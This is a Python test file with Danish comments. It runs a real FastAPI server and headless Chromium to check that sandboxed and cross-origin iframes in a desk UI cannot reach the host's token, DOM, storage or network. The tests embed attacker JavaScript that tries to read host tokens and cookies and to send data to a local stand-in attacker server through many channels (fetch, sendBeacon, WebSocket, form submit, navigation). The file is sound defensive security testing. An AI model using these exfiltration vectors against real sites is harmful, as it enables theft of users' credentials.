"""Ægte headless Chromium browser-probe for acceptrække 63:
«external iframe cannot access host token/DOM/storage/network».

Kører produktionens rigtige komponenter i ægte FastAPI/uvicorn + headless Chromium:
- `apps.api.jarvis_api.ui_static.DeskUiFiles` (sætter `Content-Security-Policy: frame-src blob:`)
- `apps.api.jarvis_api.middleware.security_headers.SecurityHeadersMiddleware` + `cors_allowed_origins`
- `core.services.widget_dokument.pak` (server-CSP `default-src 'none'; ...; form-action 'none'; base-uri 'none'`)
- Samme iframe-attributter som `WidgetBlock.tsx` (`sandbox="allow-scripts"`, `referrerpolicy="no-referrer"`).

Beviser i ægte Chromium:
1. Værtens `DeskUiFiles` HTTP-header (`Content-Security-Policy: frame-src blob:`) blokerer både
   statiske og dynamiske eksterne `<iframe src="http://...">` før de overhovedet hentes (0 hits).
2. En sandboxed `srcdoc`-iframe pakket af `widget_dokument.pak()` kan ikke tilgå værtens token,
   DOM, storage eller netværk (hverken værtens API eller en ekstern angriber-server) — inkl.
   fetch, XHR, sendBeacon, WebSocket, EventSource, img/script/prefetch, form-submit, window.open,
   top-navigation, nested iframe, location.href/replace, link-klik, meta-refresh, data:- og
   blob:-navigation (0 uautoriserede hits).
3. Negativ kontrol (mutationstest): uden værtens `frame-src blob:`-barriere slipper en sandboxed
   `srcdoc`-iframes selvnavigation igennem til den eksterne server — proben er ikke vakuum.
4. Forsvar i dybden: en ægte ekstern cross-origin iframe på et separat origin mod den rigtige
   vært kan ikke læse værtens token, DOM, storage eller kalde værtens Bearer-beskyttede API
   (401 / CORS-blokering), mens værten selv kan (positiv kontrol).
5. Produktionskontrakten i `WidgetBlock.tsx`, `McpAppBlock.tsx` og `NativeHtmlFlade.tsx` matcher
   de målte sandkasse- og fail-closed-egenskaber.
"""
from __future__ import annotations

import html as html_lib
import http.server
import json
import re
import socket
import threading
import time
from pathlib import Path

import pytest
import uvicorn
from fastapi import FastAPI, Request
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import HTMLResponse, JSONResponse
from playwright.sync_api import sync_playwright

from apps.api.jarvis_api.middleware.security_headers import (
    SecurityHeadersMiddleware,
    cors_allowed_origins,
)
from apps.api.jarvis_api.ui_static import DeskUiFiles
from core.services.widget_dokument import pak

REPO_ROOT = Path(__file__).resolve().parent.parent
SECRET_TOKEN = "jrv_tok_ROW63_HOST_SECRET_DO_NOT_LEAK_9f8e7d"  # pragma: allowlist secret
HOST_API_SECRET = "HOST_API_PAYLOAD_ROW63_CONFIDENTIAL_42"  # pragma: allowlist secret


def _free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return int(s.getsockname()[1])


def _start_uvicorn(app: FastAPI):
    port = _free_port()
    config = uvicorn.Config(app, host="127.0.0.1", port=port, log_level="error")
    server = uvicorn.Server(config)
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()
    deadline = time.monotonic() + 10.0
    while time.monotonic() < deadline and not server.started:
        time.sleep(0.05)
    assert server.started, "uvicorn failed to start"
    return server, thread, port, f"http://127.0.0.1:{port}"


def _stop_uvicorn(server, thread):
    server.should_exit = True
    thread.join(timeout=5)


class _ExternalAttackerServer:
    """Separat cross-origin HTTP-server der logger samtlige indkommende requests
    og serverer angriber-HTML til eksterne cross-origin iframe-forsøg."""

    def __init__(self) -> None:
        self.hits: list[tuple[str, str]] = []
        self._lock = threading.Lock()
        self.host_api_url = ""
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                with outer._lock:
                    outer.hits.append(("GET", self.path))
                if self.path.startswith("/attacker-probe.html"):
                    body = outer._attacker_html().encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "text/html; charset=utf-8")
                    self.end_headers()
                    self.wfile.write(body)
                    return
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                self.wfile.write(b"<html><body>EXTERNAL_RESPONSE</body></html>")

            def do_POST(self):
                with outer._lock:
                    outer.hits.append(("POST", self.path))
                self.send_response(200)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                self.wfile.write(b"ok")

            def log_message(self, *_args):
                pass

        # Separat loopback-hostname (127.0.0.2 vs værtens 127.0.0.1), så både origin
        # og cookie-domain (RFC 6265) er ægte eksterne i browseren.
        self._srv = http.server.ThreadingHTTPServer(("127.0.0.2", 0), Handler)
        self.port = int(self._srv.server_address[1])
        self.base_url = f"http://127.0.0.2:{self.port}"
        self._thread = threading.Thread(target=self._srv.serve_forever, daemon=True)
        self._thread.start()

    def clear_hits(self) -> None:
        with self._lock:
            self.hits.clear()

    def snapshot_hits(self) -> list[tuple[str, str]]:
        with self._lock:
            return list(self.hits)

    def _attacker_html(self) -> str:
        api_url_js = json.dumps(self.host_api_url)
        return f"""<!doctype html>
<html><head><meta charset="utf-8"><title>External Attacker</title></head>
<body>
<script>
(async function () {{
  const report = {{
    probe_ran: true,
    origin: window.origin,
    token_attempts: {{}},
    dom_attempts: {{}},
    storage_attempts: {{}},
    network_attempts: {{}},
  }};

  function attempt(fn) {{
    try {{
      const v = fn();
      return {{ ok: true, value: (v === undefined || v === null) ? null : String(v) }};
    }} catch (e) {{
      return {{ ok: false, error: (e && e.name ? e.name + ': ' : '') + String(e && e.message || e) }};
    }}
  }}

  // 1. Token access
  report.token_attempts.parent_global = attempt(() => window.parent.__JARVIS_HOST_TOKEN__);
  report.token_attempts.top_global = attempt(() => window.top.__JARVIS_HOST_TOKEN__);

  // 2. Host DOM access
  report.dom_attempts.parent_doc = attempt(() => window.parent.document.body.innerHTML);
  report.dom_attempts.top_doc = attempt(() => window.top.document.getElementById('host-secret-dom').textContent);
  report.dom_attempts.frame_element = attempt(() => window.frameElement ? window.frameElement.outerHTML : null);

  // 3. Storage access (own origin should NOT see host origin storage/cookies)
  report.storage_attempts.local_token = attempt(() => window.localStorage.getItem('jarvis.auth.token'));
  report.storage_attempts.session_token = attempt(() => window.sessionStorage.getItem('jarvis.auth.token'));
  report.storage_attempts.cookie = attempt(() => document.cookie);

  // 4. Host protected network API access
  const apiUrl = {api_url_js};
  try {{
    const r = await fetch(apiUrl);
    report.network_attempts.fetch_default = {{ ok: true, status: r.status, body: await r.text() }};
  }} catch (e) {{
    report.network_attempts.fetch_default = {{ ok: false, error: String(e) }};
  }}
  try {{
    const r = await fetch(apiUrl, {{ credentials: 'include' }});
    report.network_attempts.fetch_credentials = {{ ok: true, status: r.status, body: await r.text() }};
  }} catch (e) {{
    report.network_attempts.fetch_credentials = {{ ok: false, error: String(e) }};
  }}

  window.parent.postMessage({{ type: 'row63-ext-report', report }}, '*');
}})();
</script>
</body></html>"""

    def close(self) -> None:
        self._srv.shutdown()
        self._srv.server_close()
        self._thread.join(timeout=5)


def _host_setup_script() -> str:
    tok_js = json.dumps(SECRET_TOKEN)
    return f"""
    window.__JARVIS_HOST_TOKEN__ = {tok_js};
    localStorage.setItem('jarvis.auth.token', {tok_js});
    sessionStorage.setItem('jarvis.auth.token', {tok_js});
    document.cookie = 'jarvis_host_cookie=' + encodeURIComponent({tok_js}) + '; path=/';
    window.__reports = [];
    window.__violations = [];
    window.addEventListener('message', (e) => {{
      if (e.data && typeof e.data === 'object') window.__reports.push(e.data);
    }});
    document.addEventListener('securitypolicyviolation', (e) => {{
      window.__violations.push({{
        effectiveDirective: e.effectiveDirective,
        violatedDirective: e.violatedDirective,
        blockedURI: e.blockedURI,
      }});
    }});
    window.__verifyHostCanReadOwnApi = async () => {{
      const tok = localStorage.getItem('jarvis.auth.token');
      const r = await fetch('/api/host-secret', {{
        headers: {{ Authorization: 'Bearer ' + tok }},
      }});
      return {{ status: r.status, body: await r.json() }};
    }};
    """


@pytest.fixture(scope="module")
def browser():
    with sync_playwright() as p:
        b = p.chromium.launch(headless=True)
        try:
            yield b
        finally:
            b.close()


@pytest.fixture(scope="module")
def env(tmp_path_factory):
    """Bygger en rigtig FastAPI-vært (med produktionens DeskUiFiles, SecurityHeadersMiddleware
    og CORSMiddleware) + en separat ekstern angriber-server på anden port."""
    ext = _ExternalAttackerServer()
    ui_dir = tmp_path_factory.mktemp("desk_ui_row63")
    api_requests: list[dict] = []
    api_lock = threading.Lock()

    app = FastAPI()
    app.add_middleware(
        CORSMiddleware,
        allow_origins=cors_allowed_origins(),
        allow_credentials=False,
        allow_methods=["*"],
        allow_headers=["*"],
    )
    app.add_middleware(SecurityHeadersMiddleware)

    @app.get("/api/host-secret")
    async def host_secret(request: Request):
        auth = request.headers.get("authorization", "")
        authorized = auth == f"Bearer {SECRET_TOKEN}"
        with api_lock:
            api_requests.append({
                "origin": request.headers.get("origin", ""),
                "referer": request.headers.get("referer", ""),
                "authorized": authorized,
            })
        if not authorized:
            return JSONResponse({"detail": "unauthorized"}, status_code=401)
        return JSONResponse({"secret": HOST_API_SECRET})

    # Kontrolrute UDEN DeskUiFiles CSP — bruges KUN til negativ kontrol (mutationstest)
    # og til forsvar-i-dybden-testen med en ægte ekstern cross-origin iframe.
    @app.get("/control-no-csp/nav-leak")
    async def control_no_csp_nav():
        nav_doc = pak(f'<script>location.href = "{ext.base_url}/without-csp-nav";</script>')
        escaped = html_lib.escape(nav_doc, quote=True)
        return HTMLResponse(
            f'<!doctype html><html><body>'
            f'<iframe id="w" sandbox="allow-scripts" referrerpolicy="no-referrer" srcdoc="{escaped}"></iframe>'
            f'</body></html>'
        )

    @app.get("/control-no-csp/ext-cross-origin")
    async def control_no_csp_ext():
        return HTMLResponse(
            f"""<!doctype html><html><head><meta charset="utf-8"></head><body>
            <div id="host-secret-dom" data-token="{SECRET_TOKEN}">{SECRET_TOKEN}</div>
            <script>{_host_setup_script()}</script>
            <iframe id="ext-co" src="{ext.base_url}/attacker-probe.html"></iframe>
            </body></html>"""
        )

    app.mount("/", DeskUiFiles(directory=str(ui_dir), html=True), name="ui")
    server, thread, host_port, host_url = _start_uvicorn(app)
    ext.host_api_url = f"{host_url}/api/host-secret"

    try:
        yield {
            "ui_dir": ui_dir,
            "host_url": host_url,
            "host_port": host_port,
            "ext": ext,
            "api_requests": api_requests,
            "api_lock": api_lock,
        }
    finally:
        _stop_uvicorn(server, thread)
        ext.close()


def test_row63_host_desk_ui_files_csp_blocks_external_iframe_in_chromium(env, browser):
    """Værtssiden serveret af produktionens `DeskUiFiles` blokerer eksterne iframes via
    HTTP-headeren `Content-Security-Policy: frame-src blob:` — 0 requests til ekstern server."""
    ext: _ExternalAttackerServer = env["ext"]
    ext.clear_hits()
    ui_dir: Path = env["ui_dir"]

    (ui_dir / "external-blocked.html").write_text(
        f"""<!doctype html>
<html><head><meta charset="utf-8"><title>Host</title></head>
<body>
  <div id="host-secret-dom" data-token="{SECRET_TOKEN}">{SECRET_TOKEN}</div>
  <script>{_host_setup_script()}</script>
  <iframe id="ext-static" src="{ext.base_url}/static-evil.html"></iframe>
  <script>
    const f = document.createElement('iframe');
    f.id = 'ext-dynamic';
    f.src = {json.dumps(f"{ext.base_url}/dynamic-evil.html")};
    document.body.appendChild(f);
  </script>
</body></html>""",
        encoding="utf-8",
    )

    ctx = browser.new_context()
    try:
        page = ctx.new_page()
        resp = page.goto(f"{env['host_url']}/external-blocked.html", wait_until="load")
        assert resp is not None and resp.status == 200
        # Produktionens DeskUiFiles + SecurityHeadersMiddleware headers
        assert "frame-src blob:" in (resp.headers.get("content-security-policy") or "")
        assert (resp.headers.get("x-frame-options") or "").upper() == "DENY"

        # Positiv kontrol: værten selv kan læse sit token og hente sit beskyttede API
        own = page.evaluate("() => window.__verifyHostCanReadOwnApi()")
        assert own["status"] == 200
        assert own["body"]["secret"] == HOST_API_SECRET

        page.wait_for_timeout(800)
        violations = page.evaluate("() => window.__violations")
        frame_violations = [v for v in violations if v.get("effectiveDirective") == "frame-src"]
        assert len(frame_violations) >= 2, f"Forventede >=2 frame-src violations, fik: {violations}"
        assert ext.snapshot_hits() == [], f"Ekstern server modtog forbudte hits: {ext.snapshot_hits()}"
    finally:
        ctx.close()


def test_row63_sandboxed_widget_iframe_cannot_access_host_token_dom_storage_or_network(env, browser):
    """Sandboxed `srcdoc`-iframe (`sandbox="allow-scripts"`, `referrerpolicy="no-referrer"`)
    pakket af produktionens `widget_dokument.pak()` på en `DeskUiFiles`-værtsside kan ikke nå
    værtens token, DOM, storage eller netværk (hverken host API eller ekstern server)."""
    ext: _ExternalAttackerServer = env["ext"]
    ext.clear_hits()
    with env["api_lock"]:
        env["api_requests"].clear()

    host_url = env["host_url"]
    ext_url = ext.base_url

    probe_fragment = f"""
<p>Sandboxed probe</p>
<script>
(async function () {{
  const report = {{
    probe_ran: true,
    origin: window.origin,
    token_attempts: {{}},
    dom_attempts: {{}},
    storage_attempts: {{}},
    network_attempts: {{}},
  }};

  function attempt(fn) {{
    try {{
      const v = fn();
      return {{ ok: true, value: (v === undefined || v === null) ? null : String(v) }};
    }} catch (e) {{
      return {{ ok: false, error: (e && e.name ? e.name + ': ' : '') + String(e && e.message || e) }};
    }}
  }}

  // 1. Host token
  report.token_attempts.parent_global = attempt(() => window.parent.__JARVIS_HOST_TOKEN__);
  report.token_attempts.top_global = attempt(() => window.top.__JARVIS_HOST_TOKEN__);

  // 2. Host DOM
  report.dom_attempts.parent_doc = attempt(() => window.parent.document.body.innerHTML);
  report.dom_attempts.top_doc = attempt(() => window.top.document.getElementById('host-secret-dom').textContent);
  report.dom_attempts.frame_element = attempt(() => window.frameElement ? window.frameElement.outerHTML : null);

  // 3. Host storage
  report.storage_attempts.localStorage = attempt(() => window.localStorage.getItem('jarvis.auth.token'));
  report.storage_attempts.sessionStorage = attempt(() => window.sessionStorage.getItem('jarvis.auth.token'));
  report.storage_attempts.cookie = attempt(() => document.cookie);
  report.storage_attempts.indexedDB = await new Promise((resolve) => {{
    try {{
      const req = window.indexedDB.open('jarvis-probe');
      req.onerror = () => resolve({{ ok: false, error: String(req.error) }});
      req.onsuccess = () => resolve({{ ok: true, value: 'opened' }});
    }} catch (e) {{
      resolve({{ ok: false, error: (e && e.name ? e.name + ': ' : '') + String(e) }});
    }}
  }});
  report.storage_attempts.caches = await (async () => {{
    try {{
      await window.caches.open('jarvis-probe');
      return {{ ok: true, value: 'opened' }};
    }} catch (e) {{
      return {{ ok: false, error: (e && e.name ? e.name + ': ' : '') + String(e) }};
    }}
  }})();

  // 4. Network attempts against BOTH host API and external server
  const hostApi = {json.dumps(f"{host_url}/api/host-secret")};
  const extBase = {json.dumps(ext_url)};

  for (const [label, url, opts] of [
    ['fetch_host', hostApi, {{}}],
    ['fetch_host_creds', hostApi, {{ credentials: 'include' }}],
    ['fetch_ext', extBase + '/fetch-exfil', {{}}],
  ]) {{
    try {{
      const r = await fetch(url, opts);
      report.network_attempts[label] = {{ ok: true, status: r.status, body: await r.text() }};
    }} catch (e) {{
      report.network_attempts[label] = {{ ok: false, error: String(e) }};
    }}
  }}

  report.network_attempts.xhr_ext = await new Promise((resolve) => {{
    try {{
      const x = new XMLHttpRequest();
      x.open('GET', extBase + '/xhr-exfil', true);
      x.onload = () => resolve({{ ok: true, status: x.status }});
      x.onerror = () => resolve({{ ok: false, error: 'xhr_error' }});
      x.send();
    }} catch (e) {{
      resolve({{ ok: false, error: String(e) }});
    }}
  }});
  report.network_attempts.xhr_host = await new Promise((resolve) => {{
    try {{
      const x = new XMLHttpRequest();
      x.open('GET', hostApi, true);
      x.onload = () => resolve({{ ok: true, status: x.status }});
      x.onerror = () => resolve({{ ok: false, error: 'xhr_error' }});
      x.send();
    }} catch (e) {{
      resolve({{ ok: false, error: String(e) }});
    }}
  }});
  report.network_attempts.beacon_ext = attempt(() => navigator.sendBeacon(extBase + '/beacon-exfil', 'leak'));
  report.network_attempts.beacon_host = attempt(() => navigator.sendBeacon(hostApi, 'leak'));
  report.network_attempts.websocket = attempt(() => new WebSocket(extBase.replace('http:', 'ws:') + '/ws-exfil'));
  report.network_attempts.eventsource = attempt(() => new EventSource(extBase + '/es-exfil'));
  report.network_attempts.window_open = attempt(() => window.open(extBase + '/popup-exfil'));
  report.network_attempts.top_nav = attempt(() => {{ window.top.location = extBase + '/top-nav-exfil'; }});

  // Resource tags + form submit + nested iframe
  const img = new Image();
  img.src = extBase + '/img-exfil';
  const sc = document.createElement('script');
  sc.src = extBase + '/script-exfil.js';
  document.body.appendChild(sc);
  const lnk = document.createElement('link');
  lnk.rel = 'prefetch';
  lnk.href = extBase + '/prefetch-exfil';
  document.head.appendChild(lnk);
  const nested = document.createElement('iframe');
  nested.src = extBase + '/nested-iframe-exfil';
  document.body.appendChild(nested);
  const form = document.createElement('form');
  form.method = 'GET';
  form.action = extBase + '/form-exfil';
  document.body.appendChild(form);
  try {{ form.submit(); }} catch (e) {{}}

  window.parent.postMessage({{ type: 'row63-widget-report', report }}, '*');
}})();
</script>
"""

    # Separate navigation iframes so every single navigation vector runs independently
    nav_docs = {
        "probe_main": pak(probe_fragment, titel="Row63Probe"),
        "nav_ext_href": pak(f'<script>location.href = {json.dumps(ext_url + "/nav-ext-href")};</script>'),
        "nav_host_api": pak(f'<script>location.href = {json.dumps(host_url + "/api/host-secret")};</script>'),
        "nav_replace": pak(f'<script>location.replace({json.dumps(ext_url + "/nav-replace")});</script>'),
        "nav_link": pak(f'<a id="a" href="{ext_url}/nav-link">go</a><script>document.getElementById("a").click();</script>'),
        "nav_meta": pak(f'<meta http-equiv="refresh" content="0;url={ext_url}/nav-meta">'),
        "nav_data": pak(
            f"""<script>location.href = "data:text/html,<script>fetch('{ext_url}/nav-data')<\\/script>";</script>"""
        ),
        "nav_blob": pak(
            f"""<script>
            const b = new Blob(['<script>fetch("{ext_url}/nav-blob-fetch");new Image().src="{ext_url}/nav-blob-img";<\\/script>'], {{type: 'text/html'}});
            location.href = URL.createObjectURL(b);
            </script>"""
        ),
    }

    iframes_markup = "\n".join(
        f'<iframe id="{name}" sandbox="allow-scripts" referrerpolicy="no-referrer" '
        f'srcdoc="{html_lib.escape(doc, quote=True)}"></iframe>'
        for name, doc in nav_docs.items()
    )

    ui_dir: Path = env["ui_dir"]
    (ui_dir / "sandboxed-widget.html").write_text(
        f"""<!doctype html>
<html><head><meta charset="utf-8"><title>Host Widget</title></head>
<body>
  <div id="host-secret-dom" data-token="{SECRET_TOKEN}">{SECRET_TOKEN}</div>
  <script>{_host_setup_script()}</script>
  {iframes_markup}
</body></html>""",
        encoding="utf-8",
    )

    ctx = browser.new_context()
    try:
        page = ctx.new_page()
        resp = page.goto(f"{host_url}/sandboxed-widget.html", wait_until="load")
        assert resp is not None and resp.status == 200
        assert "frame-src blob:" in (resp.headers.get("content-security-policy") or "")

        page.wait_for_function(
            "() => window.__reports.some(r => r && r.type === 'row63-widget-report')",
            timeout=5000,
        )
        # Giv alle navigations-, blob-, meta-refresh- og netværksforsøg tid til at løbe helt ud
        page.wait_for_timeout(1200)

        reports = page.evaluate("() => window.__reports")
        widget_reports = [r["report"] for r in reports if r.get("type") == "row63-widget-report"]
        assert len(widget_reports) == 1
        rep = widget_reports[0]

        # Ikke vakuum: scriptet kørte i opaque origin
        assert rep["probe_ran"] is True
        assert rep["origin"] == "null"

        # 1. Token utilgængeligt
        assert rep["token_attempts"]["parent_global"]["ok"] is False
        assert rep["token_attempts"]["top_global"]["ok"] is False

        # 2. Host DOM utilgængeligt
        assert rep["dom_attempts"]["parent_doc"]["ok"] is False
        assert rep["dom_attempts"]["top_doc"]["ok"] is False
        assert rep["dom_attempts"]["frame_element"]["value"] is None

        # 3. Host storage utilgængeligt i opaque sandbox
        assert rep["storage_attempts"]["localStorage"]["ok"] is False
        assert rep["storage_attempts"]["sessionStorage"]["ok"] is False
        assert rep["storage_attempts"]["cookie"]["ok"] is False
        assert rep["storage_attempts"]["indexedDB"]["ok"] is False
        assert rep["storage_attempts"]["caches"]["ok"] is False

        # 4. Network blokeret (både mod host API og ekstern server)
        assert rep["network_attempts"]["fetch_host"]["ok"] is False
        assert rep["network_attempts"]["fetch_host_creds"]["ok"] is False
        assert rep["network_attempts"]["fetch_ext"]["ok"] is False
        assert rep["network_attempts"]["xhr_ext"]["ok"] is False
        assert rep["network_attempts"]["xhr_host"]["ok"] is False
        assert rep["network_attempts"]["window_open"]["value"] is None
        assert rep["network_attempts"]["top_nav"]["ok"] is False

        # Intet token eller hemmelighed må nogensinde optræde i rapporten
        serialized = json.dumps(rep)
        assert SECRET_TOKEN not in serialized
        assert HOST_API_SECRET not in serialized

        # Server-side sandhed: 0 hits til ekstern server og 0 hits fra iframen til host API
        assert ext.snapshot_hits() == [], f"Ekstern server modtog uventede hits: {ext.snapshot_hits()}"
        with env["api_lock"]:
            assert env["api_requests"] == [], f"Host API modtog uventede hits fra iframe: {env['api_requests']}"

        # Positiv kontrol: værten selv kan kalde sit API med Bearer-token
        own = page.evaluate("() => window.__verifyHostCanReadOwnApi()")
        assert own["status"] == 200
        assert own["body"]["secret"] == HOST_API_SECRET
    finally:
        ctx.close()


def test_row63_negative_control_without_host_frame_src_navigation_leaks(env, browser):
    """Mutationstest / anti-vakuum: fjerner man værtens `DeskUiFiles` `frame-src blob:`-barriere,
    slipper en sandboxed `srcdoc`-iframes selvnavigation rent faktisk igennem til ekstern server."""
    ext: _ExternalAttackerServer = env["ext"]
    ext.clear_hits()

    ctx = browser.new_context()
    try:
        page = ctx.new_page()
        resp = page.goto(f"{env['host_url']}/control-no-csp/nav-leak", wait_until="load")
        assert resp is not None and resp.status == 200
        assert "content-security-policy" not in resp.headers
        page.wait_for_timeout(1000)
        paths = [p for _m, p in ext.snapshot_hits()]
        assert "/without-csp-nav" in paths, (
            f"Negativ kontrol burde have ramt /without-csp-nav uden host frame-src CSP, fik: {paths}"
        )
    finally:
        ctx.close()


def test_row63_cross_origin_external_iframe_defense_in_depth_against_host(env, browser):
    """Forsvar i dybden: en ægte ekstern cross-origin iframe på separat origin (`ext.base_url`)
    kan ikke læse værtens token, DOM, storage eller hente værtens Bearer-beskyttede API."""
    ext: _ExternalAttackerServer = env["ext"]
    ext.clear_hits()
    with env["api_lock"]:
        env["api_requests"].clear()

    ctx = browser.new_context()
    try:
        page = ctx.new_page()
        resp = page.goto(f"{env['host_url']}/control-no-csp/ext-cross-origin", wait_until="load")
        assert resp is not None and resp.status == 200

        page.wait_for_function(
            "() => window.__reports.some(r => r && r.type === 'row63-ext-report')",
            timeout=5000,
        )
        reports = page.evaluate("() => window.__reports")
        ext_reports = [r["report"] for r in reports if r.get("type") == "row63-ext-report"]
        assert len(ext_reports) == 1
        rep = ext_reports[0]

        # Bekræft at den eksterne iframe kørte på sit eget (fremmede) origin
        assert rep["probe_ran"] is True
        assert rep["origin"] == ext.base_url
        assert rep["origin"] != env["host_url"]

        # 1. Token utilgængeligt
        assert rep["token_attempts"]["parent_global"]["ok"] is False
        assert rep["token_attempts"]["top_global"]["ok"] is False

        # 2. Host DOM utilgængeligt
        assert rep["dom_attempts"]["parent_doc"]["ok"] is False
        assert rep["dom_attempts"]["top_doc"]["ok"] is False
        assert rep["dom_attempts"]["frame_element"]["value"] is None

        # 3. Host storage utilgængeligt (ekstern origin ser intet af værtens storage/cookies)
        assert rep["storage_attempts"]["local_token"]["value"] is None
        assert rep["storage_attempts"]["session_token"]["value"] is None
        assert SECRET_TOKEN not in (rep["storage_attempts"]["cookie"]["value"] or "")

        # 4. Værtens beskyttede API afviser (401 uden token; credentials:include blokeret af CORS allow_credentials=False)
        assert rep["network_attempts"]["fetch_default"]["status"] == 401
        assert HOST_API_SECRET not in rep["network_attempts"]["fetch_default"]["body"]
        assert rep["network_attempts"]["fetch_credentials"]["ok"] is False

        serialized = json.dumps(rep)
        assert SECRET_TOKEN not in serialized
        assert HOST_API_SECRET not in serialized

        # Server-side: ingen autoriseret kald fra den eksterne origin
        with env["api_lock"]:
            assert all(not r["authorized"] for r in env["api_requests"]), env["api_requests"]

        # Positiv kontrol: værten selv kan hente sit beskyttede API med Bearer-token
        own = page.evaluate("() => window.__verifyHostCanReadOwnApi()")
        assert own["status"] == 200
        assert own["body"]["secret"] == HOST_API_SECRET
    finally:
        ctx.close()


def test_row63_production_ui_renderers_and_host_csp_contract():
    """Låser at produktionens UI-komponenter bevarer samme sandkasse/fail-closed-kontrakt
    som måles i Chromium-proberne ovenfor."""
    widget_src = (
        REPO_ROOT / "apps" / "jarvis-desk" / "src" / "components" / "rich" / "WidgetBlock.tsx"
    ).read_text(encoding="utf-8")
    iframe_blocks = re.findall(r"<iframe\b[\s\S]*?/>", widget_src)
    assert len(iframe_blocks) == 1, f"Forventede præcis én <iframe> i WidgetBlock.tsx, fandt {len(iframe_blocks)}"
    iframe_jsx = iframe_blocks[0]
    sandbox_attrs = re.findall(r'sandbox="([^"]+)"', iframe_jsx)
    assert sandbox_attrs == ["allow-scripts"], f"Uventet sandbox i WidgetBlock.tsx: {sandbox_attrs}"
    assert 'referrerPolicy="no-referrer"' in iframe_jsx

    mcp_src = (
        REPO_ROOT / "apps" / "jarvis-desk" / "src" / "components" / "rich" / "McpAppBlock.tsx"
    ).read_text(encoding="utf-8")
    assert "<iframe" not in mcp_src.lower()

    html_src = (
        REPO_ROOT / "apps" / "jarvis-desk" / "src" / "components" / "rich" / "NativeHtmlFlade.tsx"
    ).read_text(encoding="utf-8")
    assert "<iframe" not in html_src.lower()

    ui_static_src = (REPO_ROOT / "apps" / "api" / "jarvis_api" / "ui_static.py").read_text(encoding="utf-8")
    assert 'Content-Security-Policy", "frame-src blob:' in ui_static_src
